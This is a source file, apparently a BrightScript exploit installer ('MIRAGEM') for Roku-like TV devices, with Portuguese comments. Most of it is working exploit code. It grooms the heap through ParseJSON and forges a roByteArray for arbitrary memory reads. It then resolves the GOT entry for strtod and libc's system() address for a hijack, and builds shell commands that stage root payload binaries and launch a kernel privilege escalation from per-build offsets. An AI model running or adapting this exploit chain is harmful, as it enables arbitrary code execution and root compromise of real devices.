    fakeHex = dynJsonEscHex32(listNext) + dynJsonEscHex32(listPrev) + dynJsonEscHex32(robaClass) + dynJsonEscHex32(&h41414141) + dynJsonEscHex32(&h42424242) + dynJsonEscHex32(domain) + dynJsonEscHex32(bufBase) + dynJsonEscHex32(&h20202020) + "ffffff"
    rba = CreateObject("roByteArray")
    rba.FromHexString(fakeHex)
    fakeEsc = rba.ToAsciiString()
    raw = ReadAsciiFile(tplFile)
    if raw = invalid or raw = "" then
        dynNote(st, "fake groom: template ausente/vazio " + tplFile)
        return invalid
    end if
    marker = "FAKEPLACEHOLDER00"
    mp = Instr(1, raw, marker)
    if mp = 0 then
        dynNote(st, "fake groom: marker FAKEPLACEHOLDER00 ausente em " + tplFile)
        return invalid
    end if
    pre = Left(raw, mp - 1)
    suf = Mid(raw, mp + Len(marker))
    src = pre + fakeEsc + suf
    hold = []
    pad = "PPPPPPPPPPPPPPPPPPPPPPPPPPPPPP"
    for i = 0 to 4095
        tag = "H" + Right("0000" + Str(i).Trim(), 4)
        hold.Push(Left(pad, 30 - Len(tag)) + tag)
    end for
    if st["fakeHolds"] = invalid then st["fakeHolds"] = []
    st["fakeHolds"].Push(hold)
    j = ParseJSON(src)
    if j = invalid then
        dynNote(st, "fake groom: ParseJSON invalid em " + tplFile)
        return invalid
    end if
    if st["fakeJs"] = invalid then st["fakeJs"] = []
    st["fakeJs"].Push(j)
    return j[keyLetter]
end function
function dynFaByte(v as Object, W as LongInteger, addr as LongInteger) as LongInteger
    idx = addr - W
    if idx < 0 or idx > &hffffff then return -1
    b = v.GetSignedByte(Int(idx))
    if b < 0 then b = b + 256
    return b
end function
function dynFaU32(v as Object, W as LongInteger, addr as LongInteger) as LongInteger
    diff = addr - W
    if diff < 0 or diff > &hfffffc then return -1
    if (diff and 3) <> 0 then return -2
    idx = Int(diff / 4)
    x = v.GetSignedLong(idx)
    if x < 0 then x = x + 4294967296.0
    return x
end function
function dynFaU16(v as Object, W as LongInteger, addr as LongInteger) as LongInteger
    lo = dynFaByte(v, W, addr)
    hi = dynFaByte(v, W, addr + 1)
    if lo < 0 or hi < 0 then return -1
    return lo + hi * 256
end function
function dynFaCStr(v as Object, W as LongInteger, addr as LongInteger, maxLen as Integer) as String
    s2 = ""
    for i = 0 to maxLen - 1
        b = dynFaByte(v, W, addr + i)
        if b <= 0 then exit for
        s2 = s2 + Chr(b)
    end for
    return s2
end function
function dynElfDynPtr(val as LongInteger, loadBias as LongInteger, elfAddr as LongInteger) as LongInteger
    if loadBias = 0 then return val
    if val >= elfAddr and val < (elfAddr + 16777216) then return val
    return loadBias + val
end function
function dynElfInfo(v as Object, W as LongInteger, elfAddr as LongInteger) as Object
    if dynFaU32(v, W, elfAddr) <> &h464c457f then return invalid
    phoff = dynFaU32(v, W, elfAddr + &h1c)
    phentsize = dynFaU16(v, W, elfAddr + &h2a)
    phnum = dynFaU16(v, W, elfAddr + &h2c)
    if phoff < 0 or phentsize < 32 or phnum <= 0 or phnum > 32 then return invalid
    loadVaddr = -1
    dynVaddr = 0
    for i = 0 to phnum - 1
        ph = elfAddr + phoff + i * phentsize
        typ = dynFaU32(v, W, ph)
        if typ = 1 and loadVaddr < 0 then loadVaddr = dynFaU32(v, W, ph + 8)
        if typ = 2 then dynVaddr = dynFaU32(v, W, ph + 8)
    end for
    if loadVaddr < 0 or dynVaddr = 0 then return invalid
    loadBias = elfAddr - loadVaddr
    return { loadBias: loadBias, dynAddr: loadBias + dynVaddr, elfAddr: elfAddr }
end function
function dynReadDynamic(v as Object, W as LongInteger, info as Object) as Object
    d = { symtab: 0, strtab: 0, strsz: 0, syment: 0, jmprel: 0, pltrelsz: 0, pltrel: 0, rel: 0, relsz: 0, gnuhash: 0, hash: 0 }
    addr = info.dynAddr
    for i = 0 to 63
        tag = dynFaU32(v, W, addr + i * 8)
        if tag = 0 then exit for
        val = dynFaU32(v, W, addr + i * 8 + 4)
        if tag = 6 then d.symtab = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 5 then d.strtab = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 10 then d.strsz = val
        if tag = 11 then d.syment = val
        if tag = 23 then d.jmprel = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 2 then d.pltrelsz = val
        if tag = 20 then d.pltrel = val
        if tag = 17 then d.rel = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 18 then d.relsz = val
        if tag = &h6ffffef5 then d.gnuhash = dynElfDynPtr(val, info.loadBias, info.elfAddr)
        if tag = 4 then d.hash = dynElfDynPtr(val, info.loadBias, info.elfAddr)
    end for
    return d
end function
function dynSymNameMatches(v as Object, W as LongInteger, symtab as LongInteger, syment as LongInteger, strtab as LongInteger, symIdx as Integer, target as String) as Boolean
    if symIdx <= 0 then return false
    symAddr = symtab + symIdx * syment
    stName = dynFaU32(v, W, symAddr)
    if stName <= 0 then return false
    return dynFaCStr(v, W, strtab + stName, 64) = target
end function
function dynScanRelTable(v as Object, W as LongInteger, info as Object, d as Object, relAddr as LongInteger, relSize as LongInteger, target as String) as LongInteger
    if relAddr <= 0 or relSize <= 0 then return 0
    count = Int(relSize / 8)
    for i = 0 to count - 1
        ra = relAddr + i * 8
        off = dynFaU32(v, W, ra)
        ri = dynFaU32(v, W, ra + 4)
        if off >= 0 and ri > 0 then
            symIdx = Int(ri / 256)
            rtype = ri - symIdx * 256
            if rtype = 22 or rtype = 21 then
                if dynSymNameMatches(v, W, d.symtab, d.syment, d.strtab, symIdx, target) then
                    return info.loadBias + off
                end if
            end if
        end if
    end for
    return 0
end function
function dynFindGotForSymbol(v as Object, W as LongInteger, info as Object, d as Object, target as String) as LongInteger
    got = dynScanRelTable(v, W, info, d, d.jmprel, d.pltrelsz, target)
    if got = 0 then got = dynScanRelTable(v, W, info, d, d.rel, d.relsz, target)
    return got
end function
function dynGnuHashOf(name as String) as Double
    h = 5381.0
    for i = 1 to Len(name)
        c = Asc(Mid(name, i, 1))
        h = h * 33.0 + c
        h = h - Int(h / 4294967296.0) * 4294967296.0
    end for
    return h
end function
function dynLookupGnuSymbol(v as Object, W as LongInteger, info as Object, d as Object, target as String) as LongInteger
    gh = d.gnuhash
    if gh <= 0 then return 0
    nbuckets = dynFaU32(v, W, gh)
    symoffset = dynFaU32(v, W, gh + 4)
    bloomSize = dynFaU32(v, W, gh + 8)
    if nbuckets <= 0 or bloomSize <= 0 then return 0
    buckets = gh + 16 + bloomSize * 4
    chains = buckets + nbuckets * 4
    h = dynGnuHashOf(target)
    bidx = h mod nbuckets
    idx = dynFaU32(v, W, buckets + Int(bidx) * 4)
    if idx < symoffset then return 0
    h2 = h mod 2
    for stp = 0 to 100000
        cv = dynFaU32(v, W, chains + Int(idx - symoffset) * 4)
        if cv < 0 then return 0
        cv2 = cv mod 2
        if cv2 = h2 then
            symAddr = d.symtab + idx * d.syment
            stName = dynFaU32(v, W, symAddr)
            if stName > 0 then
                if dynFaCStr(v, W, d.strtab + stName, 64) = target then
                    stVal = dynFaU32(v, W, symAddr + 4)
                    if stVal >= 0 then return info.loadBias + stVal
                    return 0
                end if
            end if
        end if
        if cv2 <> 0 then exit for
        idx = idx + 1
    end for
    return 0
end function
function dynFindLibBaseByFake(v as Object, W as LongInteger, startAddr as LongInteger) as LongInteger
    page = Int(startAddr / 4096) * 4096
    for i = 0 to 4096
        if page < W then exit for
        val = dynFaU32(v, W, page)
        if val = &h464c457f then return page
        page = page - 4096
    end for
    return 0
end function
function dynPrepareParseJson() as Boolean
    st = { summary: "", dynHdrRaw12: 0, dynHdrShortRaw: 0, dynHdrRecovered: 0, dynHdrPageEdge: 0 }
    m.installer.disc = st
    m.installer.discOk = false
    print "MIRAGEM: dyn start (runtime discovery sem tabela)"
    leak = 0
    high3 = 0
    for attempt = 1 to 4
        leak = dynLeak(st)
        high3 = leak >> 8
        print "MIRAGEM: dyn leak try="; attempt; " leak="; leak
        if leak > 0 and (leak and 255) = 90 and high3 >= &h10000 and high3 <= &hffffff then
            b1 = high3 and 255
            b2 = (high3 >> 8) and 255
            b3 = (high3 >> 16) and 255
            if b1 <> 0 and b2 <> 0 and b3 <> 0 and high3 <> &h505050 then exit for
        end if
        if leak > 0 then
            if high3 = &h505050 then
                dynNote(st, "leak try=" + Str(attempt).Trim() + " rejeitado: marcador P-spray 0x505050")
            else
                dynNote(st, "leak try=" + Str(attempt).Trim() + " rejeitado: low=0x" + dynHex2(leak and 255) + " high3=0x" + dynPtrHex(high3))
            end if
        end if
        leak = 0
    end for
    if leak <= 0 then
        dynFailSummary(st, "Discovery dinamica: p11b/split nao retornou classHigh3 valido apos 4 tentativas")
        return false
    end if
    ' bucket de 256 B (classHigh3 << 8); nao exigir alinhamento 4K
    page = (leak >> 8) * 256
    domain = page + 1
    align = dynAlignLabel(page)
    print "MIRAGEM: dyn classHigh3=0x"; dynPtrHex(leak >> 8); " page=0x"; dynPtrHex(page); " align="; align
    dynSetupReader(st, domain, page + 4)
    if st["rJ"] = invalid then
        dynFailSummary(st, "Discovery dinamica: falha ao criar reader split (ParseJSON invalid) sem leituras")
        return false
    end if
    found = 0
    libNamePtr = 0
    scanReadOk = 0
    scanShort = 0
    scanEmpty = 0
    scanMaxLen = 0
    scanNameShort = 0
    scanNameEmpty = 0
    scanNameBad = 0
    scanNameOut = 0
    region = page and &hfff00000
    wantRO = "726F537472696E67"
    wantLen = Int(Len(wantRO) / 2)
    for low = 0 to 252 step 4
        b = dynFakeRead(st, domain, page + low)
        cnt = b.Count()
        if cnt > scanMaxLen then scanMaxLen = cnt
        if cnt >= 12 then
            scanReadOk = scanReadOk + 1
            np = dynU32(b.GetSignedLong(2))
            if np > 4096 and np >= region and np < region + 1048576 then
                nb = dynFakeRead(st, domain, np)
                ncnt = nb.Count()
                if ncnt > 0 then
                    if nb.ToHexString() = wantRO then
                        found = page + low
                        libNamePtr = np
                        exit for
                    end if
                    if ncnt < wantLen then
                        scanNameShort = scanNameShort + 1
                    else
                        scanNameBad = scanNameBad + 1
                    end if
                else
                    scanNameEmpty = scanNameEmpty + 1
                end if
            else
                scanNameOut = scanNameOut + 1
            end if
        else if cnt > 0 then
            scanShort = scanShort + 1
        else
            scanEmpty = scanEmpty + 1
        end if
    end for
    if found = 0 then
        dynCleanupReader(st)
        st["dynScan"] = { bucket: page, align: align, slots: 64, ok12: scanReadOk, short: scanShort, empty: scanEmpty, maxLen: scanMaxLen, nameShort: scanNameShort, nameEmpty: scanNameEmpty, nameBad: scanNameBad, nameOut: scanNameOut }
        msg = "Discovery dinamica: roString nao localizada/confirmada em bucket=0x" + dynPtrHex(page) + " align=" + align + " (varredura 64 slots: header>=12B=" + Str(scanReadOk).Trim() + ", curtos/NUL=" + Str(scanShort).Trim() + ", vazios=" + Str(scanEmpty).Trim() + ", maxLen=" + Str(scanMaxLen).Trim() + ", name curto=" + Str(scanNameShort).Trim() + ", name vazio=" + Str(scanNameEmpty).Trim() + ", name fora=" + Str(scanNameOut).Trim() + ")"
        if scanShort > 0 or scanEmpty > 0 or scanNameShort > 0 or scanNameEmpty > 0 then
            msg = msg + "; leituras curtas/NUL impedem header de 12B ou nome completo (layout 16.0 nao assumido)"
        end if
        dynFailSummary(st, msg)
        return false
    end if
    dynProbeClassLayout(st, domain, found, page)
    roba = dynFindClassByName(st, domain, page, "726F427974654172726179", found)
    if roba = 0 then
        dynCleanupReader(st)
        dynFailSummary(st, "Discovery dinamica: roByteArray nao encontrada a partir de roString=0x" + dynPtrHex(found) + " (" + dynWalkSummary(st) + ")")
        return false
    end if
    libBase = dynFindLibBaseByReader(st, domain, libNamePtr)
    if libBase = 0 then
        dynCleanupReader(st)
        dynFailSummary(st, "Discovery dinamica: base ELF libBrightScript nao encontrada a partir de namePtr=0x" + dynPtrHex(libNamePtr) + " (" + dynLibScanSummary(st) + ")")
        return false
    end if
    print "MIRAGEM: dyn roString=0x"; dynPtrHex(found); " roByteArray=0x"; dynPtrHex(roba); " libBrightScript=0x"; dynPtrHex(libBase)
    buf1 = dynChooseBufBase(libBase, &h111104)
    if buf1 = 0 then
        dynCleanupReader(st)
        dynFailSummary(st, "Discovery dinamica: nao foi possivel escolher janela de leitura para libBrightScript (base=0x" + dynPtrHex(libBase) + ")")
        return false
    end if
    v1 = dynFullFakeGroom(st, "pkg:/discovery_fake_lib.json", "b", roba, page, buf1)
    if v1 = invalid then
        dynCleanupReader(st)
        dynFailSummary(st, "Discovery dinamica: falha ao criar fake roByteArray (libBrightScript)")
        return false
    end if
    verify = dynFaU32(v1, buf1, libBase)
    if verify <> &h464c457f then
        dynCleanupReader(st)
        dynFailSummary(st, "Discovery dinamica: fake roByteArray nao leu ELF libBrightScript (base=0x" + dynPtrHex(libBase) + " verify=0x" + dynPtrHex(verify) + ")")
        return false
    end if
    dynCleanupReader(st)
    print "MIRAGEM: dyn fake lib ok buf=0x"; dynPtrHex(buf1); " ELF ok; reader limpo"
    x = Val("1")
    info1 = dynElfInfo(v1, buf1, libBase)
    if info1 = invalid then
        dynFailSummary(st, "Discovery dinamica: ELF libBrightScript invalido (base=0x" + dynPtrHex(libBase) + ")")
        return false
    end if
    dyn1 = dynReadDynamic(v1, buf1, info1)
    gotStrtod = dynFindGotForSymbol(v1, buf1, info1, dyn1, "strtod")
    if gotStrtod <= 0 then
        dynFailSummary(st, "Discovery dinamica: GOT strtod nao encontrado via ELF/dynamic/rel.plt (libBase=0x" + dynPtrHex(libBase) + ")")
        return false
    end if
    strtod = dynFaU32(v1, buf1, gotStrtod)
    if strtod <= 0 then
        dynFailSummary(st, "Discovery dinamica: GOT strtod invalida (got=0x" + dynPtrHex(gotStrtod) + " val=0x" + dynPtrHex(strtod) + ")")
        return false
    end if
    print "MIRAGEM: dyn GOT strtod=0x"; dynPtrHex(gotStrtod); " strtod=0x"; dynPtrHex(strtod)
    buf2 = dynChooseBufBase(strtod, &h400104)
    if buf2 = 0 then
        dynFailSummary(st, "Discovery dinamica: nao foi possivel escolher janela de leitura para libc (strtod=0x" + dynPtrHex(strtod) + ")")
        return false
    end if
    v2 = dynFullFakeGroom(st, "pkg:/discovery_fake_libc.json", "p", roba, page, buf2)
    if v2 = invalid then
        dynFailSummary(st, "Discovery dinamica: falha ao criar fake roByteArray (libc)")
        return false
    end if
    libcBase = dynFindLibBaseByFake(v2, buf2, strtod)
    if libcBase = 0 then
        dynFailSummary(st, "Discovery dinamica: base ELF libc nao encontrada a partir de strtod=0x" + dynPtrHex(strtod))
        return false
    end if
    info2 = dynElfInfo(v2, buf2, libcBase)
    if info2 = invalid then
        dynFailSummary(st, "Discovery dinamica: ELF libc invalido (base=0x" + dynPtrHex(libcBase) + ")")
        return false
    end if
    dyn2 = dynReadDynamic(v2, buf2, info2)
    sysAddr = dynLookupGnuSymbol(v2, buf2, info2, dyn2, "system")
    if sysAddr <= 0 then
        dynFailSummary(st, "Discovery dinamica: symbol system nao encontrado em libc (GNU_HASH; libcBase=0x" + dynPtrHex(libcBase) + ")")
        return false
    end if
    idxG = gotStrtod - buf1
    if idxG < 0 or idxG > &hfffffc then
        dynFailSummary(st, "Discovery dinamica: offset da GOT fora da janela (got=0x" + dynPtrHex(gotStrtod) + " buf=0x" + dynPtrHex(buf1) + ")")
        return false
    end if
    st["discPage"] = page
    st["discPageAlign"] = align
    st["discRoString"] = found
    st["discRoByteArray"] = roba
    st["discLibBase"] = libBase
    st["discLibcBase"] = libcBase
    st["discGotStrtod"] = gotStrtod
    st["discStrtod"] = strtod
    st["discSysAddr"] = sysAddr
    st["discIdxByte"] = Int(idxG)
    st["discBuf1"] = buf1
    st["discBuf2"] = buf2
    st["discV1"] = v1
    st["discV2"] = v2
    summary = "libBrightScript=0x" + dynPtrHex(libBase) + " roString=0x" + dynPtrHex(found) + " roByteArray=0x" + dynPtrHex(roba) + " GOT strtod=0x" + dynPtrHex(gotStrtod) + " strtod=0x" + dynPtrHex(strtod) + " libc=0x" + dynPtrHex(libcBase) + " system=0x" + dynPtrHex(sysAddr) + " bucketAlign=" + align
    st["summary"] = summary
    m.installer.discSummary = summary
    m.installer.fakeV = v1
    if st["fakeJs"] <> invalid and st["fakeJs"].Count() > 0 then m.installer.fakeJ = st["fakeJs"][0]
    m.installer.origStrtod = strtod
    m.installer.sysAddr = sysAddr
    m.installer.idxByte = Int(idxG)
    m.installer.gotOverwritten = false
    m.installer.discOk = true
    print "MIRAGEM: dyn ok "; summary
    return true
end function

function findParseJsonTarget(info as Object) as Object
    if m.bsTargets = invalid then return invalid
    print "MIRAGEM: findParseJsonTarget raw os='"; info.os; "' build='"; info.build; "' buildNumber='"; info.buildNumber; "' model='"; info.model; "' hw='"; info.hw; "' modelNumber='"; info.modelNumber; "' modelName='"; info.modelName; "' modelDisplay='"; info.modelDisplay; "' ecp="; info.ecp
    for each t in m.bsTargets
        tos = getStr(t, "os")
        sb = getStr(t, "software_build")
        tbuild = getStr(t, "build")
        suffix = tbuild
        p = Instr(1, tbuild, ".")
        if p > 0 then suffix = Mid(tbuild, p + 1)
        osOk = osCompatible(tos, info)
        buildOk = false
        if sb <> "" and (TrimStr(info.build) = sb or TrimStr(info.build) = tos + "." + sb) then buildOk = true
        if suffix <> "" and Instr(1, info.buildNumber, suffix) > 0 then buildOk = true
        if tbuild <> "" and Instr(1, info.raw, tbuild) > 0 then buildOk = true
        modelOk = targetModelCompatible(t, info)
        print "MIRAGEM: target "; getStr(t, "id"); " osOk="; osOk; " buildOk="; buildOk; " modelOk="; modelOk
        print "MIRAGEM: target need os='"; tos; "' sb='"; sb; "' suffix='"; suffix; "' model_ids='"; targetModelText(t); "' dev os='"; info.os; "' build='"; info.build; "' buildNumber='"; info.buildNumber; "' model='"; deviceModelText(info); "'"
        if not modelOk then
            print "MIRAGEM: ParseJSON target "; getStr(t, "id"); " ignorado: modelo/hardware nao validado ou diferente (dev="; deviceModelText(info); " alvo="; targetModelText(t); "); OS/build iguais NAO bastam"
        end if
        if osOk and buildOk and modelOk then
            print "MIRAGEM: ParseJSON target MATCH "; getStr(t, "id")
            return t
        end if
    end for
    print "MIRAGEM: ParseJSON target MISMATCH (OS/build/modelo fora de targets.json)"
    return invalid
end function

function findKernelTarget(kernelText as String, info as Object) as Object
    if m.kernelTargets = invalid then return invalid
    ver = kvLine(kernelText, "VERSION")
    uname = kvLine(kernelText, "UNAME")
    buildline = kvLine(kernelText, "BUILD")
    plid = kvLine(kernelText, "PLID")
    print "MIRAGEM: kernel raw VERSION='"; ver; "' UNAME='"; uname; "' BUILD='"; buildline; "' PLID='"; plid; "'"
    print "MIRAGEM: kernel raw modelo dev='"; deviceModelText(info); "' model='"; info.model; "' hw='"; info.hw; "' modelNumber='"; info.modelNumber; "' modelName='"; info.modelName; "'"
    for each kt in m.kernelTargets
        kver = getStr(kt, "kernel")
        kbuild = getStr(kt, "build")
        karch = getStr(kt, "arch")
        kos = getStr(kt, "os")
        suffix = kbuild
        p = Instr(1, kbuild, ".")
        if p > 0 then suffix = Mid(kbuild, p + 1)
        kernelOk = kver <> "" and (Instr(1, ver, kver) > 0 or Instr(1, uname, kver) > 0)
        archOk = karch = "" or Instr(1, LCase(uname), LCase(karch)) > 0
        buildOk = false
        if suffix <> "" then
            if Instr(1, buildline, suffix) > 0 or Instr(1, plid, suffix) > 0 then buildOk = true
            if Instr(1, "" + info.buildNumber, suffix) > 0 then buildOk = true
        end if
        osOk = osCompatible(kos, info)
        modelOk = targetModelCompatible(kt, info)
        print "MIRAGEM: kernel target "; getStr(kt, "id"); " kernelOk="; kernelOk; " archOk="; archOk; " buildOk="; buildOk; " osOk="; osOk; " modelOk="; modelOk
        print "MIRAGEM: kernel need ver='"; kver; "' arch='"; karch; "' suffix='"; suffix; "' os='"; kos; "' model_ids='"; targetModelText(kt); "'"
        print "MIRAGEM: kernel dev VERSION='"; ver; "' UNAME='"; uname; "' BUILD='"; buildline; "' PLID='"; plid; "' ECPbn='"; info.buildNumber; "' modelo='"; deviceModelText(info); "'"
        if not modelOk then
            print "MIRAGEM: kernel target "; getStr(kt, "id"); " ignorado: modelo/hardware nao validado ou diferente (dev="; deviceModelText(info); " alvo="; targetModelText(kt); "); OS/build/kernel iguais NAO bastam"
        end if
        if kernelOk and archOk and buildOk and osOk and modelOk then
            print "MIRAGEM: kernel target MATCH "; getStr(kt, "id"); " ghostlock_version="; getInt(kt, "ghostlock_version")
            if not targetGhostlockOk(kt) then
                print "MIRAGEM: kernel target METADADO GhostLock invalido (bloqueado): "; getStr(kt, "id")
                return invalid
            end if
            return kt
        end if
    end for
    print "MIRAGEM: kernel target MISMATCH -> GhostLock bloqueado (fallback seguro)"
    return invalid
end function

sub resetInstallerLog()
    m.installer.logText = ""
    lb = m.top.findNode("instLog")
    if lb <> invalid then lb.text = ""
end sub

sub instLogLine(s as String)
    if s = invalid then s = ""
    t = m.installer.logText
    if Len(t) > 0 then t = t + Chr(10)
    t = t + s
    if Len(t) > 2600 then t = Right(t, 2600)
    m.installer.logText = t
    lb = m.top.findNode("instLog")
    if lb <> invalid then lb.text = t
end sub

sub enterManagerMode()
    m.mode = "manager"
    m.view = "home"
    m.zone = "nav"
    m.top.findNode("navBg").visible = true
    m.top.findNode("navGroup").visible = true
    m.top.findNode("navFoot").visible = true
    m.top.findNode("instLog").visible = false
    m.top.findNode("instLogBg").visible = false
    m.rows = []
    showView("home")
    updateFocusVisual()
end sub

sub enterInstallerMode()
    m.mode = "installer"
    m.view = "installer"
    m.zone = "content"
    m.sel = 0
    m.scroll = 0
    m.top.findNode("navBg").visible = false
    m.top.findNode("navGroup").visible = false
    m.top.findNode("navFoot").visible = false
    m.top.findNode("tiles").visible = false
    m.top.findNode("instLog").visible = true
    m.top.findNode("instLogBg").visible = true
    renderInstallerView()
    updateFocusVisual()
end sub

sub bridgeMarkerPrep()
    ok = WriteAsciiFile("tmp:/miragem_bridge.txt", "MIRAGEM")
end sub

function bridgePrefix() as String
    return "d=$(ls -dt /tmp/plugin/*/tmp:/miragem_bridge.txt 2>/dev/null | head -n 1); d=${d%/miragem_bridge.txt}; "
end function

function copyPayloadCmd() as String
    return bridgePrefix() + "p=${d%/tmp:}; mkdir -p /tmp/appx; chmod 755 /tmp/appx; cp -f $p/pkg:/bin/* /tmp/appx/ 2>/dev/null; chmod 755 /tmp/appx/gx_bind_soft /tmp/appx/rootagent_clean /tmp/appx/srpatch /tmp/appx/sroot_tool /tmp/appx/u501sh /tmp/appx/after_root.sh 2>/dev/null; echo COPY_OK > $d/copy.log"
end function

function targetEnvText(kt as Object) as String
    if kt = invalid then return ""
    if not targetGhostlockOk(kt) then return ""
    sr = kt["superroot"]
    offs = kt["offsets"]
    if sr = invalid or offs = invalid then return ""
    ver = getInt(kt, "ghostlock_version")
    bs = getStr(kt, "build_suffix")
    if bs = "" then
        b = getStr(kt, "build")
        p = Instr(1, b, ".")
        if p > 0 then bs = Mid(b, p + 1) else bs = b
    end if
    lines = []
    lines.Push("format=1")
    lines.Push("id=" + getStr(kt, "id"))
    lines.Push("ghostlock_version=" + Str(ver).Trim())
    if ver = 2 then
        sm = getStr(kt, "stamp_mode")
        if sm = "" then sm = "v2"
        lines.Push("stamp_mode=" + sm)
    end if
    lines.Push("model=" + getStr(kt, "model"))
    lines.Push("model_ids=" + targetModelIdsCsv(kt))
    lines.Push("model_numbers=" + modelListCsv(targetModelNumbers(kt)))
    lines.Push("model_names=" + modelListCsv(targetModelNames(kt)))
    lines.Push("hw_models=" + modelListCsv(targetHwModels(kt)))
    lines.Push("os=" + getStr(kt, "os"))
    lines.Push("build=" + getStr(kt, "build"))
    lines.Push("build_suffix=" + bs)
    lines.Push("kernel=" + getStr(kt, "kernel"))
    lines.Push("arch=" + getStr(kt, "arch"))
    lines.Push("supported=1")
    lo = 0
    if sr["lock_optional"] = true then lo = 1
    lines.Push("lock_optional=" + Str(lo).Trim())
    lines.Push("lock=" + fieldStr(sr, "grsec_lock"))
    lines.Push("grsec_block=" + fieldStr(sr, "grsec_block"))
    lines.Push("grsec_lock=" + fieldStr(sr, "grsec_lock"))
    keys = ["_stext", "init_cred", "tcp_wmem_data", "__per_cpu_offset", "runqueues", "rq_curr", "rq_idle", "task_fs", "task_nsproxy", "task_real_cred", "task_cred", "fs_root", "mnt_namespace_root", "rb_erase", "current_chrooted", "page_offset", "task_size", "thread_size"]
    if ver = 2 then keys.Push("ghost_buf"): keys.Push("init_task"): keys.Push("init_fs"): keys.Push("init_nsproxy"): keys.Push("panic_on_oops")
    for each k in keys
        v = fieldStr(offs, k)
        if v <> "" then lines.Push(k + "=" + v)
    end for
    ap = sr["apply"]
    if ap <> invalid and ap.Count() > 0 then
        txt = ""
        for each x in ap
            if txt <> "" then txt = txt + ","
            txt = txt + "" + x
        end for
        lines.Push("apply=" + txt)
    end if
    le = sr["left_enabled"]
    if le <> invalid and le.Count() > 0 then
        txt = ""
        for each x in le
            if txt <> "" then txt = txt + ","
            txt = txt + "" + x
        end for
        lines.Push("left_enabled=" + txt)
    end if
    fl = sr["flags"]
    if fl <> invalid then
        for each name in fl
            lines.Push("flag." + name + "=" + fieldStr(fl, name))
        end for
    end if
    out = ""
    for each ln in lines
        out = out + ln + Chr(10)
    end for
    return out
end function

function writeSelectedTargetFiles(kt as Object) as Boolean
    env = targetEnvText(kt)
    if env = "" then return false
    ok1 = WriteAsciiFile("tmp:/target.env", env)
    jk = FormatJson(kt)
    if jk = invalid then jk = "{}"
    ok2 = WriteAsciiFile("tmp:/target.json", jk + Chr(10))
    return ok1 and ok2
end function

function installTargetFilesCmd() as String
    return bridgePrefix() + "mkdir -p /tmp/appx; chmod 755 /tmp/appx; cp -f $d/target.env /tmp/appx/target.env; cp -f $d/target.json /tmp/appx/target.json 2>/dev/null; chmod 644 /tmp/appx/target.env /tmp/appx/target.json 2>/dev/null; echo TARGET_ENV_OK > $d/targetenv.log"
end function

function isLegacyH536xIdentity(kt as Object) as Boolean
    if kt = invalid then return false
    if getStr(kt, "id") <> "h536x-15.0.4.5537" then return false
    if getStr(kt, "kernel") <> "4.9.118" then return false
    if Instr(1, getStr(kt, "build"), "04E05537A") = 0 then return false
    if not targetHasH536xModel(kt) then return false
    return true
end function

function hasAnyV2Offset(kt as Object) as Boolean
    if kt = invalid then return false
    offs = kt["offsets"]
    if offs = invalid then return false
    keys = ["ghost_buf", "init_task", "init_fs", "init_nsproxy", "panic_on_oops"]
    for each k in keys
        v = fieldStr(offs, k)
        if v <> "" then return true
    end for
    return false
end function

function v2OffsetsPresent(kt as Object) as Boolean
    if kt = invalid then return false
    offs = kt["offsets"]
    if offs = invalid then return false
    keys = ["ghost_buf", "init_task", "init_fs", "init_nsproxy", "panic_on_oops"]
    for each k in keys
        v = fieldStr(offs, k)
        if v = "" or Instr(1, UCase(v), "TODO") > 0 then return false
        if Left(LCase(v), 2) <> "0x" or Len(v) < 5 then return false
    end for
    return true
end function

function isLegacyH536xTarget(kt as Object) as Boolean
    if not isLegacyH536xIdentity(kt) then return false
    if getInt(kt, "ghostlock_version") <> 1 then return false
    if hasAnyV2Offset(kt) then return false
    return true
end function

function isV2GhostlockTarget(kt as Object) as Boolean
    if kt = invalid then return false
    if isLegacyH536xIdentity(kt) then return false
    if getInt(kt, "ghostlock_version") <> 2 then return false
    if targetModelTokens(kt).Count() = 0 then return false
    if not v2OffsetsPresent(kt) then return false
    sm = getStr(kt, "stamp_mode")
    if sm <> "" and sm <> "classic" and sm <> "v2" then return false
    return true
end function

function targetGhostlockOk(kt as Object) as Boolean
    if kt = invalid then return false
    ver = getInt(kt, "ghostlock_version")
    if ver = 1 then return isLegacyH536xTarget(kt)
    if ver = 2 then return isV2GhostlockTarget(kt)
    return false
end function

function legacyPayloadCmd() as String
    ' H536X legacy 1.2.0 validado: so' aplica se o target.env em /tmp/appx for o v1 do 15.0.4
    return bridgePrefix() + "p=${d%/tmp:}; [ -f /tmp/appx/target.env ] && grep -qx 'id=h536x-15.0.4.5537' /tmp/appx/target.env && grep -qx 'ghostlock_version=1' /tmp/appx/target.env && ! grep -qE '^(ghost_buf|init_task|init_fs|init_nsproxy|panic_on_oops)=' /tmp/appx/target.env || { echo LEGACY_ENV_BAD > $d/legacy.log; exit 0; }; cp -f $p/pkg:/bin/legacy_h536x/* /tmp/appx/ 2>/dev/null; chmod 755 /tmp/appx/gx_bind_soft /tmp/appx/srpatch /tmp/appx/sroot_tool /tmp/appx/after_root.sh 2>/dev/null; echo LEGACY_OK > $d/legacy.log"
end function

function verifyKernelCmd() as String
    return bridgePrefix() + "{ echo ID=$(id 2>&1); echo UNAME=$(uname -a 2>&1); echo PLID=$(cat /etc/BUILD_PLID 2>/dev/null); echo BUILD=$(cat /etc/build-info 2>/dev/null); echo VERSION=$(head -n 1 /proc/version 2>/dev/null); echo MAPS; cat /proc/$PPID/maps 2>&1 | head -n 40; } > $d/kernel.txt 2>&1"
end function

function ghostLaunchCmd() as String
    ' O subshell fecha todos os fds 0..127 e chama setsid; o gx_bind_soft esc
    ' faz fork e o pai retorna na hora, deixando o filho (~20s de GhostLock)
    ' em sessao/pgid proprios. Assim o Val(cmd) retorna rapido (sem timeout do
    ' SceneGraph) e o app restaura o GOT e vai pollando o after_root.sh.
    return "( cd /; i=0; while [ $i -lt 128 ]; do eval ""exec $i>&-""; i=$((i+1)); done; exec /bin/busybox setsid /tmp/appx/gx_bind_soft esc )"
end function

function pollAfterRootCmd() as String
    return bridgePrefix() + "cat /tmp/appx/after.log 2>/dev/null > $d/after.log; echo '--- rootagent ---' >> $d/after.log; cat /tmp/appx/rootagent.log 2>/dev/null >> $d/after.log; echo '--- gx ---' >> $d/after.log; cat /tmp/appx/gx.log 2>/dev/null >> $d/after.log"
end function

function startU501Cmd() as String
